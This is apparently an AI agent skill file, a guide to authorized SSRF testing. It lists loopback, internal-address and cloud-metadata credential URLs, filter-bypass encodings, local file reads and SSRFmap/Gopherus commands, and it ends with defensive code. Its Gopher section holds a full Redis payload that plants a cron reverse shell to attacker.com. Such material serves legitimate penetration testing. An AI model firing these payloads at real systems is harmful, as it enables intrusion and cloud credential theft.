---
name: ssrf
description: "Invoke this skill when the task is authorized testing of server-side request forgery (SSRF): identifying SSRF input points, loopback and internal address probing, bypass techniques, cloud metadata access, gopher/dict/file protocol abuse, SSRFmap/Gopherus/Burp Collaborator usage, reporting, and defenses."
---

<!-- Ported from AntiFox (AGPL-3.0), skills/ssrf-testing -->

# SSRF (Server-Side Request Forgery) Testing

## Overview

SSRF (Server-Side Request Forgery) is a vulnerability that abuses the server to issue requests, which can be used to reach internal network resources, scan ports, or bypass firewalls. This skill provides methods for detecting, exploiting, and defending against SSRF.

## Vulnerability Principle

The application accepts a URL parameter and requests that URL. The attacker can control the request target, which leads to:
- Internal network resource access
- Local file reading
- Port scanning
- Firewall bypass
- Cloud service metadata access

## Testing Methodology

### 1. Identify SSRF Input Points

**Common features:**
- URL preview/screenshot
- File upload (remote URL)
- Webhook callbacks
- API proxy
- Data import
- Image processing
- PDF generation

### 2. Basic Detection

**Test the local loopback:**
```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
```

**Test internal IPs:**
```
http://192.168.1.1
http://10.0.0.1
http://172.16.0.1
```

**Test the file protocol:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
```

### 3. Bypass Techniques

**IP address encoding:**
```
127.0.0.1 -> 2130706433 (decimal)
127.0.0.1 -> 0x7f000001 (hexadecimal)
127.0.0.1 -> 0177.0.0.1 (octal)
```

**DNS resolution bypass:**
```
127.0.0.1.xip.io
127.0.0.1.nip.io
localtest.me
```

**URL redirect:**
```
http://attacker.com/redirect -> http://127.0.0.1
```

**Protocol confusion:**
```
http://127.0.0.1:80@evil.com
http://evil.com#@127.0.0.1
```

## Exploitation Techniques

### Internal Network Probing

**Port scanning:**
```bash
# Using Burp Intruder
http://127.0.0.1:22
http://127.0.0.1:3306
http://127.0.0.1:6379
http://127.0.0.1:8080
http://127.0.0.1:9200
```

**Identify services:**
- Response time differences
- Error messages
- HTTP status codes
- Response content

### Cloud Service Metadata

**AWS EC2:**
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**Google Cloud:**
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
```

**Azure:**
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01
```

**Alibaba Cloud:**
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Attacking Internal Applications

**Access admin consoles:**
```
http://127.0.0.1:8080/admin
http://192.168.1.100/phpmyadmin
```

**Redis unauthorized access:**
```
http://127.0.0.1:6379
# Then send Redis commands
```

**FastCGI attack:**
```
http://127.0.0.1:9000
# Use the FastCGI protocol to execute commands
```

## Advanced Exploitation

### Gopher Protocol

**Send arbitrary protocol data:**
```
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aquit%0d%0a
```

**Redis command execution:**
```
gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$57%0d%0a%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0a%0a%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a
```

### Dict Protocol

**Port scanning and information gathering:**
```
dict://127.0.0.1:6379/info
dict://127.0.0.1:3306/status
```

### File Protocol

**Read local files:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
file:///proc/self/environ
```

## Tool Usage

### SSRFmap

```bash
# Basic scan
python3 ssrfmap.py -r request.txt -p url

# Port scan
python3 ssrfmap.py -r request.txt -p url -m portscan

# Cloud metadata
python3 ssrfmap.py -r request.txt -p url -m cloud
```

### Gopherus

```bash
# Generate a Gopher payload
python gopherus.py --exploit redis
```

### Burp Collaborator

**Detect blind SSRF:**
```
http://burpcollaborator.net
# Watch for DNS/HTTP requests
```

## Verification and Reporting

### Verification Steps

1. Confirm that the request target can be controlled
2. Verify internal resource access or port scanning
3. Assess the scope of impact (internal network penetration, data disclosure, etc.)
4. Record the complete PoC
5. Record the confirmed vulnerability with the `report_finding` tool (the platform's only entry point for findings): location, type, severity, reproduction steps/PoC, and remediation.

### Reporting Points

- Vulnerability location and input parameter
- Reachable internal resources or ports
- Complete exploitation steps and PoC
- Remediation advice (URL allowlist, disable dangerous protocols, etc.)

## Defenses

### Recommended Measures

1. **URL allowlist**
   ```python
   ALLOWED_DOMAINS = ['example.com', 'cdn.example.com']
   parsed = urlparse(url)
   if parsed.netloc not in ALLOWED_DOMAINS:
       raise ValueError("Domain not allowed")
   ```

2. **Disable dangerous protocols**
   - Allow only http/https
   - Block file://, gopher://, dict://, etc.

3. **IP address filtering**
   ```python
   import ipaddress
   
   def is_internal_ip(ip):
       return ipaddress.ip_address(ip).is_private or \
              ipaddress.ip_address(ip).is_loopback
   ```

4. **Validate using DNS resolution**
   - Resolve the domain name to get the IP
   - Verify whether the IP is within an internal range

5. **Network isolation**
   - Restrict the server's outbound network access
   - Use a proxy server

## Notes

- Test only in authorized testing environments
- Avoid impacting internal systems
- Be aware of which protocols are supported
- Mind the request rate during testing to avoid triggering protections
